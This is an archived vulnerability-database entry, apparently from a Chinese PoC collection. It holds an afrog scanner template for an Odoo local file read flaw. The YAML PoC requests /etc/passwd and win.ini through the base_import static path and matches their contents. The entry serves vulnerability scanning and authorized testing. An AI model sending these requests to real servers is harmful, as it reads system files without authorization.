---
title: 'odoo-file-read: Odoo file read'
cve: ''
severity: 高危
type: ''
vendor: odoo
product: Odoo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/odoo-file-read.yaml
biupoc_url: https://poc.biu.life/ti/sG-C1FywiOglWcf-130ytF7YYu9_7PVV4_DKq4d_0_UqKyOQs7fc44OZBOC1p8oC
references:
- https://github.com/EmreOvunc/Odoo-12.0-LFI-Vulnerabilities
- https://www.exploit-db.com/exploits/48609
- https://harishchowdary412.medium.com/odoo-local-file-inclusion-misconfiguration-of-database-13d9a025be5f
- https://beaglesecurity.com/blog/vulnerability/odoo-lfi.html
- https://www.odoo.com/security-report
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
---

# odoo-file-read: Odoo file read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sG-C1FywiOglWcf-130ytF7YYu9_7PVV4_DKq4d_0_UqKyOQs7fc44OZBOC1p8oC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Odoo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Odoo file read vulnerability.

## PoC

```yaml
id: odoo-file-read

info:
  name: Odoo file read
  author: amos1
  severity: high
  description: |-
    Odoo file read vulnerability.
  tags: odoo,fileread
  created: 2024/06/25

rules:
  linux0:
    request:
      method: GET
      path: /base_import/static/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  win0:
    request:
      method: GET
      path: /base_import/static/c:/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: win0() || linux0()
```

独立文件：[`pocs/2025/2025_odoo-file-read-odoo-file-read.yaml`](../../pocs/2025/2025_odoo-file-read-odoo-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/odoo-file-read.yaml
- https://github.com/EmreOvunc/Odoo-12.0-LFI-Vulnerabilities
- https://www.exploit-db.com/exploits/48609
- https://harishchowdary412.medium.com/odoo-local-file-inclusion-misconfiguration-of-database-13d9a025be5f
- https://beaglesecurity.com/blog/vulnerability/odoo-lfi.html
- https://www.odoo.com/security-report
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
